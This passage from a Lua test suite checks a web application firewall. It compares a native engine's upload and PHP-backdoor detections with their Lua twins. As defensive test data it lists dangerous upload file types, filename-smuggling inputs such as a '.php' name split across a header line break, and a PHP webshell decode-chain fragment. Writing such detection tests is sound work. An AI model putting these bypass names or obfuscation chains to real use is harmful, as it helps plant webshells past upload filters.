    check(r == W .. SAID and rid == id and n == 0, s .. ", source native: " .. tostring(r))
    r, a, rid, n = ask(H(TAG), miss, here())
    check(r == W .. TAG and a == "block" and rid == id, s .. ", source native, the engine alone: " .. tostring(r))
    check(ask(NONE, hit, here()) == nil, s .. ", source native, the engine clean")
    check(ask(nil, hit, here()) == W .. SAID, s .. ", source native, no line: the Lua twin")
    cfg.native_source[id] = "shadow"
  end

  -- where the Lua does not ask, the engine's hit is nothing: 401 on a plugin upload,
  -- 414 anywhere but a Joomla asset upload (every plugin zip has PHP in it)
  cur = 401
  set_only({ rule_upload_filename = "block" })
  local BOTH = NONE .. " 401:UPLOAD_FNAME_PHP;t=raw;o=0;past=0 414:ZIP_PHP;t=raw;o=0;past=0"
  local r, _, _, n = ask(BOTH, part("; filename=\"a.php\"", "a"), function(c) c.uri, c.args = "/wp-admin/update.php", "action=upload-plugin" end)
  check(r == nil and n == 0 and next(N()) == nil, "401, a plugin upload: " .. tostring(r))
  cur = 414
  set_only({ rule_upload_archive_php = "block" })
  for _, src in ipairs({ "shadow", "native" }) do
    cfg.native_source[414] = src
    r, _, _, n = ask(BOTH, zip("a/b.php"))
    check(r == nil and n == 0 and next(N()) == nil, "414 at " .. src .. ", another endpoint: " .. tostring(r))
  end
  cfg.native_source[414] = "shadow"

  -- every kind the Lua has, in the engine's words, and which reading found it
  local det = require("cfm_waf_detectors")
  local H = { ["content-type"] = PARTS }
  for name, kind in pairs({
    ["a.php"] = "PHP", ["a.php5.jpg"] = "PHP", ["a.phtml"] = "PHTML", ["a.pht"] = "PHT", ["a.phar"] = "PHAR",
    [".user.ini"] = "USER_INI", ["php.ini"] = "PHP_INI", [".htaccess"] = "HTACCESS", [".htpasswd"] = "HTPASSWD",
    [".env"] = "ENV", ["web.config"] = "WEB_CONFIG", ["a.aspx"] = "ASP", ["a.asax"] = "ASA", ["a.asmx"] = "ASMX",
    ["a.ascx"] = "ASCX", ["a.jspx"] = "JSP", ["a.cer"] = "CER", ["a.cdx"] = "CDX", ["a.war"] = "WAR",
    ["a.class"] = "CLASS", ["a.exe"] = "EXE", ["a.sh"] = "SH", ["a.cgi"] = "CGI", ["a.pl"] = "PL",
  }) do
    local got = det.upload_filename_kind(det.detect_upload_filename(part("; filename=\"" .. name .. "\"", "a"), H))
    check(got == "UPLOAD_FNAME_" .. kind, name .. ": " .. tostring(got))
  end
  check(det.upload_filename_kind(nil) == nil and det.upload_archive_kind(nil) == nil, "no tag, no kind")
  for _, t in ipairs({
    { "; filename='a.php'", "single" }, { "; filename=a.php", "bare" }, { "; filename*=UTF-8''a%2Ephp", "star" },
    { "; filename=a\"b.php", "line" }, { "; filename*=\"a b.php;", "starline" }, { "; filename=\"a.png\"", nil },
    { "; filename=\"a\\b.php\"", "quoted,slash:1" },
    -- names only PHP's reading has, and what tells why the engine may not
    { "; filename=\"shell.p\r\nhp\"", "php" }, { "; filename=\"x/shell.p\r\nhp\"", "php,slash:1" },
    { "; name=\"\"; filename=\"shell.p\r\nhp\"", "php,name:empty" },
    { "; name=\"\"; filename=\"a.png\"\r\n\r\nx\r\n--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.p\r\nhp\"", "php" },
    { "; name=\"\"; filename=\"a.php\"", "quoted" },
    { "; name=\"a]\"; filename=\"x/shell.p\r\nhp\"", "php,slash:1,name:bad" },
    { "; name=\"a]\"; filename=\"a.png\"\r\n\r\nx\r\n--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.p\r\nhp\"", "php,name:bad" },
  }) do
    local why = det.upload_filename_why(part(t[1], "a"), H)
    check(why:match(",by:(.+)$") == t[2], t[1] .. ": " .. why)
  end
  -- the bytes the Lua has end in the part's headers: in a line, or behind one
  local cut = part("; filename=\"shell.p\r\nhp\"\r\nX: a", "")
  for _, last in ipairs({ "X: a", "X: a\r\n" }) do
    local why = det.upload_filename_why(cut:sub(1, cut:find(last, 1, true) + #last - 1), H)
    check(why:find(",by:php,head:cut$"), "a body that ends in the part's headers: " .. why)
  end
  check(det.upload_archive_php_why(part("", "PK\1\2 PK\1\2 PK\3\4"), H):find(",files:0,joined:0,zip:1,dir:2$"), "414's why=")
  set_only({ rule_php_file_body = "logonly" })
end

-- ── native_state: this worker's rules for /__ssl_debug ──────────────────────
do
  local v1 = function() return 1 end
  -- the FFI takes an unsigned int: a longer id never reaches it
  waf._native_set_loaded(function(s, n, id)
    assert(id < 2 ^ 32, "an id past unsigned int")
    return yes(s, n, id)
  end, v1)
  check(waf.native_state(SET, "4294967296") == "waf=ok\nwaf_engine=1\nwaf_loaded=", "an id past 9 digits")
  waf._native_set_loaded(yes, v1)
  check(waf.native_state(SET, "416,402") == "waf=ok\nwaf_engine=1\nwaf_loaded=416", "the loaded ids")
  check(waf.native_state("ffffffffffff", "416") == "waf=ok\nwaf_engine=1\nwaf_loaded=", "another set: none")
  waf._native_set_loaded(nil)
  check(waf.native_state(SET, "416") == "waf=none", "no engine")
  waf._native_set_loaded(yes)
  check(waf.native_state(SET, "416") == "waf=none", "no version symbol")
  waf._native_set_loaded(yes, v1)
  for _, q in ipairs({ { nil, nil }, { SET, nil }, { "zz", "416" }, { SET .. "0", "416" }, { SET, "" },
                       { SET, "416;x" }, { SET, ("1,"):rep(2100) } }) do
    check(waf.native_state(q[1], q[2]) == nil, "not asked: " .. tostring(q[1]) .. " " .. tostring(q[2]):sub(1, 20))
  end
  check(waf.native_state(SET, "99999999999999999999") == "waf=ok\nwaf_engine=1\nwaf_loaded=", "an id out of range")
end

-- ── One parse per line, not one per rule ────────────────────────────────────
do
  local real, n = string.gmatch, 0
  string.gmatch = function(s, p) if p == "%S+" then n = n + 1 end; return real(s, p) end
  local all = function() return 1 end
  local v, tag
  for id = 1, 20 do waf.native_verdict(id, NONE .. " 7:SEVEN;t=raw;o=1;past=0 nr", all) end
  check(n == 1, "a malformed line, 20 rules: " .. n .. " parses")
  n = 0
  for id = 400, 420 do
    v, tag = waf.native_verdict(id, LINE, all)
    check(v == (id == 416 and "hit" or "miss") and tag == (id == 416 and "PHP_FILE" or nil), "rule " .. id)
  end
  check(n == 1, "21 rules: " .. n .. " parses")
  -- the next request's line is its own
  check(waf.native_verdict(416, NONE, all) == "miss", "a clean line after a hit")
  check(waf.native_verdict(416, LINE, all) == "hit", "a hit after a clean line")
  v, tag = waf.native_verdict(416, NONE .. " nr=416", all)
  check(v == nil and tag == "nr", "nr= after a hit")
  ngx.var.cfm_waf_hits = nil
  v, tag = waf.native_verdict(416, nil, all)
  check(v == nil and tag == "no_line", "no line after one")
  ngx.var.cfm_waf_hits = LINE
  check(waf.native_verdict(416, nil, all) == "hit", "the line from the variable")
  ngx.ctx.cfm_resumed_post = true
  v, tag = waf.native_verdict(416, nil, all)
  check(v == nil and tag == "resumed", "a resumed POST, the line known")
  ngx.ctx.cfm_resumed_post, ngx.var.cfm_waf_hits = nil, nil
  string.gmatch = real
end

-- ── check() reads the line once, and only its own ───────────────────────────
do
  local det, var, reads = require("cfm_waf_detectors"), ngx.var, 0
  local lines = {}
  -- the coroutine that runs, or 0 for the test itself
  local function who()
    local co, main = coroutine.running()
    return co and not main and co or 0
  end
  -- the variable of whichever request runs now
  ngx.var = setmetatable({}, { __index = function(_, k)
    if k ~= "cfm_waf_hits" then return var[k] end
    reads = reads + 1
    return lines[who()]
  end })
  waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)
  set_only({ rule_php_char_pool_obfuscation = "logonly", rule_php_superglobal_callable = "logonly", rule_php_decode_chain = "logonly" })
  local src = cfg.native_source
  -- 434 at shadow: its Lua, which stops one request below, runs on a clean line too
  for _, id in ipairs({ 431, 436 }) do src[id] = "native" end
  local function tag() return (select(2, waf.check(upload("text/plain", "hello")))) end
  local HIT = NONE .. " 436:DECODE_CHAIN;t=raw;o=0;past=0"
  lines[0] = HIT
  check(tag() == "WAF_BACKDOOR:DECODE_CHAIN" and reads == 1, "three rules: " .. reads .. " reads")
  -- the same table of headers again, with another line
  local c = upload("text/plain", "hello")
  check(select(2, waf.check(c)) == "WAF_BACKDOOR:DECODE_CHAIN", "a hit")
  lines[0] = NONE
  check(select(2, waf.check(c)) == nil, "the same headers, a clean line")
  -- two requests, each stopped between its rules while the other runs
  local real = det.detect_php_superglobal_callable
  det.detect_php_superglobal_callable = function(...) if who() ~= 0 then coroutine.yield() end; return real(...) end
  for _, order in ipairs({ { 1, 2, 1, 2 }, { 1, 2, 2, 1 } }) do
    local co, got = {}, {}
    for i = 1, 2 do co[i] = coroutine.create(function() got[i] = tag() or "clean" end) end
    lines[co[1]], lines[co[2]] = HIT, NONE
    for _, i in ipairs(order) do assert(coroutine.resume(co[i])) end
    check(got[1] == "WAF_BACKDOOR:DECODE_CHAIN" and got[2] == "clean",
      "two requests at once: " .. tostring(got[1]) .. ", " .. tostring(got[2]))
  end
  det.detect_php_superglobal_callable, ngx.var = real, var
  for _, id in ipairs({ 431, 436 }) do src[id] = "shadow" end
end

-- ── At "native": the engine first, the Lua only where it must ───────────────
-- For every rule: on a clean line its Lua twin does not run, but for one request in
-- waf._native_sample; it runs on a hit, without an answer, past the window, for an
-- answer that is not used, and always in shadow.
do
  local det = require("cfm_waf_detectors")
  local minute = 20000
  local pad = ("a"):rep(3000)
  local FILE = "--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.txt\"\r\n\r\nhello\r\n--B--\r\n"
  local PARTS = "multipart/form-data; boundary=B"
  local RULES = {
    [401] = { "rule_upload_filename", "detect_upload_filename", PARTS, FILE },
    [402] = { "rule_upload_content", "detect_upload_content", PARTS, FILE },
    [403] = { "rule_upload_obfuscation", "detect_upload_obfuscation", PARTS, FILE },
    [404] = { "rule_php_webshell_body", "detect_php_webshell_body" },
    [405] = { "rule_script_obfuscation", "detect_script_obfuscation" },
    [412] = { "rule_polyglot_upload", "detect_polyglot_upload", PARTS, FILE },
    [414] = { "rule_upload_archive_php", "detect_upload_archive_php", PARTS, FILE,
              "option=com_x&task=asset.uploadCustomIcon" },
    [415] = { "rule_upload_content_deep", "detect_upload_content_deep", PARTS, FILE },
    [416] = { "rule_php_file_body", "detect_php_file_body" },
    [417] = { "rule_php_webshell_body_deep", "detect_php_webshell_body", nil, pad },
    [426] = { "rule_upload_content_whole", "detect_upload_content_whole", PARTS, FILE },
    [431] = { "rule_php_char_pool_obfuscation", "detect_php_char_pool_obfuscation" },
    [434] = { "rule_php_superglobal_callable", "detect_php_superglobal_callable" },
    [436] = { "rule_php_decode_chain", "detect_php_decode_chain" },
    [437] = { "rule_php_encoded_opener", "detect_php_encoded_opener" },
    [438] = { "rule_php_encoded_opener_b64", "detect_php_encoded_opener" },
    [439] = { "rule_php_numeric_xor_obfuscation", "detect_php_numeric_xor_obfuscation" },
  }
  -- (the rules on a request: cfm_waf_native_request_test.lua)
  local request = require("cfm_waf_native_request").RULES
  local alone = {} -- no twin
  for _, id in ipairs(waf.NATIVE_ALONE) do alone[id] = true end
  for id in pairs(cfg.native_source) do check(RULES[id] or request[id] or alone[id], id .. ": not in this table") end
  local every = waf._native_sample
  check(every == 64, "the sample is one in 64")
  waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)

  for id, t in pairs(RULES) do
    local s = "at native, " .. id
    -- 437 and 438 are one detector's: skipped only when both are clean at native
    local pair = (id == 437 or id == 438) and { 437, 438 } or { id }
    local rules = {}
    for _, i in ipairs(pair) do rules[RULES[i][1]] = "logonly" end
    set_only(rules)
    local real, ran = det[t[2]], 0
    det[t[2]] = function(...) ran = ran + 1; return real(...) end
    local function put(src) for _, i in ipairs(pair) do cfg.native_source[i] = src end end
    local function ask(line, f)
      minute = minute + 1
      ngx.now = function() return minute * 300 end
      waf._native_summary.by_id = {}
      ngx.var.cfm_waf_hits = line
      local c = upload(t[3] or "text/plain", t[4] or "hello")
      c.args = t[5] or ""
      if f then f(c) end
      ran = 0
      local _, r = waf.check(c)
      return ran, waf._native_summary.by_id[id] or {}, r
    end
    local HIT = NONE .. " " .. id .. ":SOME_TAG;t=raw;o=0;past=0"
    if id == 403 or id == 405 then HIT = HIT:gsub("SOME_TAG", "OBFUSCATED_0001") end
    put("shadow")
    local n, c = ask(NONE)
    check(n == 1 and c.compared == 1 and c.agree == 1 and c.lua_skipped == nil, s .. ": shadow runs the Lua")

    put("native")
    for _, i in ipairs(pair) do waf._native_tick[i] = 0 end
    n, c = ask(NONE)
    check(n == 0 and c.lua_skipped == 1 and c.compared == nil, s .. ", clean: the Lua ran " .. n)
    n, c = ask(HIT)
    -- (at least: why= of the parity line calls some of them again)
    check(n >= 1 and c.compared == 1 and c.native_only == 1 and c.lua_skipped == nil, s .. ", a hit: the Lua ran " .. n)
    n, c = ask(nil)
    check(n == 1 and c.no_line == 1 and c.lua_skipped == nil, s .. ", no line: the Lua ran " .. n)
    n, c = ask(NONE .. " nr=" .. id)
    check(n == 1 and c.nr == 1 and c.lua_skipped == nil, s .. ", nr=: the Lua ran " .. n)
    n, c = ask(NONE .. " " .. id .. ":FAR;t=raw;o=40000;past=1")
    check(n == 1 and c.past == 1 and c.lua_skipped == nil, s .. ", past the window: the Lua ran " .. n)
    waf._native_set_loaded(function(_, _, i) return i ~= id and 1 or 0 end)
    n, c = ask(NONE)
    check(n == 1 and c.not_loaded == 1 and c.lua_skipped == nil, s .. ", not loaded: the Lua ran " .. n)
    waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)
    ngx.ctx.cfm_resumed_post = true
    n, c = ask(NONE)
    check(n == 1 and c.resumed == 1 and c.lua_skipped == nil, s .. ", a resumed POST: the Lua ran " .. n)
    ngx.ctx.cfm_resumed_post = nil
    n, c = ask(NONE, function(x) x.skip_rule_ids = { [id] = true } end)
    check(n == 1 and next(c) == nil, s .. ", excluded: the Lua ran " .. n)
    n, c = ask(NONE, function(x) x.critical_only = true end)
    check(n == 1 and next(c) == nil, s .. ", critical_only: the Lua ran " .. n)

    -- a request the two are not compared on: the Lua's alone. 415 on one whose
    -- Content-Type gives the Lua more than the engine's 16 KB, too
    if id == 401 or id == 402 or id == 414 or id == 415 then
      for _, ct in ipairs({ "text/plain", id == 415 and "application/json, multipart/form-data; boundary=B" or nil,
                              id == 415 and { "application/xml", PARTS } or nil }) do
        n, c = ask(NONE, function(x) x.headers["content-type"] = ct end)
        check(n == 1 and next(c) == nil, s .. ", " .. tostring(type(ct) == "table" and "two lines" or ct) .. ": the Lua ran " .. n)
      end
    end

    -- one in `every`, and the count says which
    for _, i in ipairs(pair) do waf._native_tick[i] = nil end
    local runs, skipped, compared = 0, 0, 0
    for _ = 1, 3 * every do
      n, c = ask(NONE)
      runs, skipped, compared = runs + n, skipped + (c.lua_skipped or 0), compared + (c.compared or 0)
    end
    check(runs == 3 and compared == 3 and skipped == 3 * every - 3,
      s .. ", the sample: ran " .. runs .. ", compared " .. compared .. ", skipped " .. skipped)
    -- one of a pair at shadow: the detector runs for it
    for _, i in ipairs(pair) do
      if #pair == 2 then
        cfg.native_source[i] = "shadow"
        n, c = ask(NONE)
        check(n == 1 and c.compared == 1 and c.lua_skipped == nil, s .. ", " .. i .. " at shadow: the Lua ran " .. n)
        cfg.native_source[i] = "native"
      end
    end
    put("shadow")
    det[t[2]] = real
  end

  -- the samples of two rules do not fall on one request
  for i in pairs(waf._native_tick) do waf._native_tick[i] = nil end
  set_only({ rule_php_char_pool_obfuscation = "logonly", rule_php_decode_chain = "logonly" })
  cfg.native_source[431], cfg.native_source[436] = "native", "native"
  local both, each = 0, 0
  for _ = 1, 2 * every do
    waf._native_summary.by_id = {}
    ngx.var.cfm_waf_hits = NONE
    waf.check(upload("text/plain", "hello"))
    local a, b = waf._native_summary.by_id[431].compared, waf._native_summary.by_id[436].compared
    if a and b then both = both + 1 end
    if a or b then each = each + 1 end
  end
  check(both == 0 and each == 4, "two rules' samples: " .. both .. " together of " .. each)

  -- a sampled miss that the Lua disagrees with is logged, and the engine decides
  set_only({ rule_php_decode_chain = "logonly" })
  waf._native_tick[436] = every - 1
  local n = parity_lines()
  local _, r = waf.check(upload("text/plain", "gzinflate(Base64_Decode (strrev($p)))"))
  check(r == nil and parity_lines() == n + 1 and logged[#logged]:find(" src=native why=len:37,", 1, true)
    and logged[#logged]:find("rule=436 lua=DECODE_CHAIN native=- ", 1, true), "a sampled miss: " .. tostring(logged[#logged]))
  cfg.native_source[431], cfg.native_source[436] = "shadow", "shadow"
  set_only({ rule_php_decode_chain = "logonly" })
  waf.check(upload("text/plain", "gzinflate(Base64_Decode (strrev($p)))"))
  check(parity_lines() == n + 2 and not logged[#logged]:find("src=", 1, true), "in shadow the line has no src=")
end

-- ── The operator's native_source: by rule ───────────────────────────────────
do
  local function load(over, more)
    local keep = package.loaded["cfm_waf"]
    package.loaded["cfm_waf"], package.loaded["cfm_waf_config"] = nil, { native_source = over }
    for k, v in pairs(more or {}) do package.loaded["cfm_waf_config"][k] = v end
    local n = #logged
    local c = require("cfm_waf").get_config()
    package.loaded["cfm_waf"], package.loaded["cfm_waf_config"] = keep, nil
    local lines = {}
    for i = n + 1, #logged do if logged[i]:find("native_source", 1, true) then lines[#lines + 1] = logged[i] end end
    return c.native_source, lines
  end
  local src, lines = load({ [434] = "native", [402] = "lua" })
  check(src[434] == "native" and src[402] == "lua" and #lines == 0, "two rules set")
  for id in pairs(cfg.native_source) do
    check(id == 434 or id == 402 or src[id] == "native", id .. " stays as shipped: " .. tostring(src[id]))
  end
  src, lines = load({ [434] = "nativ", [311] = "native", ["402"] = "lua" })
  check(src[434] == "native" and src[311] == nil and src["402"] == nil and src[402] == "native" and #lines == 3,
    "a wrong word, a rule with no twin, a string key: " .. #lines)
  check(lines[1] and (lines[1] .. lines[2] .. lines[3]):find("native_source[string 402] = lua ignored", 1, true),
    "a string key says so: " .. tostring(lines[1]))
  check(load("lua") == "lua", "the word lua: every rule the Lua's")
  -- a rule on a request, the same
  src, lines = load({ [104] = "native", [336] = "lua" })
  check(src[104] == "native" and src[336] == "native" and #lines == 1
    and lines[1]:find("native_source[336] = lua ignored: only cfm-edge's engine has this rule", 1, true),
    "a rule without a Lua: " .. tostring(lines[1]))
  src, lines = load({ [10017] = "native", [512] = "lua" })
  check(src[10017] == "native" and src[512] == "lua" and #lines == 0, "10017 at native: " .. tostring(lines[1]))
  for _, v in ipairs({ "native", "shadow", true, 1 }) do
    src, lines = load(v)
    check(type(src) == "table" and src[434] == "native" and #lines == 1, "native_source = " .. tostring(v) .. ": as shipped, logged")
  end

  -- another limit than the shipped one: the Lua decides, whatever the file says
  local shipped, known = waf.get_config(), { uri_scan_len = true, bad_ua_min_score = true }
  for _, k in ipairs(waf._native_limits) do
    known[k] = true
    for _, v in ipairs({ shipped[k] * 4, shipped[k] - 1, "x" }) do
      -- one on a request has limits of its own (cfm_waf_native_request.lua)
      src, lines = load({ [404] = "native", [434] = "native", [402] = "lua", [104] = "native" }, { [k] = v })
      check(src[404] == "shadow" and src[434] == "shadow" and src[402] == "lua" and src[104] == "native" and #lines == 1
        and lines[1]:find("16 rule(s) at native kept in shadow, the Lua decides: " .. k .. " = " .. v, 1, true),
        k .. " = " .. v .. ": " .. tostring(lines[1]))
    end
    src, lines = load({ [404] = "native" }, { [k] = tostring(shipped[k]) })
    check(src[404] == "native" and #lines == 0, k .. ", the shipped value as a string")
    src, lines = load({ [404] = "shadow" }, { [k] = shipped[k] * 4 })
    check(src[404] == "shadow" and #lines == 1 and lines[1]:find(" 16 rule(s) ", 1, true), k .. ", one in shadow already: " .. tostring(lines[1]))
  end
  -- a new length or score: a twin's goes into NATIVE_LIMITS, another's in `known`
  for k in pairs(shipped) do
    check(known[k] or not (k:find("scan_len$") or k:find("min_score$")), k .. ": not in NATIVE_LIMITS")
  end
  -- the bytes of a body the Lua gets
  local det = require("cfm_waf_detectors")
  local cut = det.BODY_CUT
  check(cut == 32768, "the body the Lua gets: " .. tostring(cut))
  for _, v in ipairs({ 65536, 16384 }) do
    det.BODY_CUT = v
    src, lines = load({ [401] = "native", [501] = "native" })
    check(src[401] == "shadow" and src[501] == "shadow" and src[10017] == "native" and src[104] == "native" and src[301] == "native" and #lines == 1 and lines[1]:find("CFM_WAF_BODY_MAX_LEN = " .. v, 1, true), "a body of " .. v)
  end
  det.BODY_CUT = cut
end

if fails > 0 then
  io.stderr:write(fails .. " failure(s)\n")
  os.exit(1)
end
print("cfm_waf_native_test: ok")
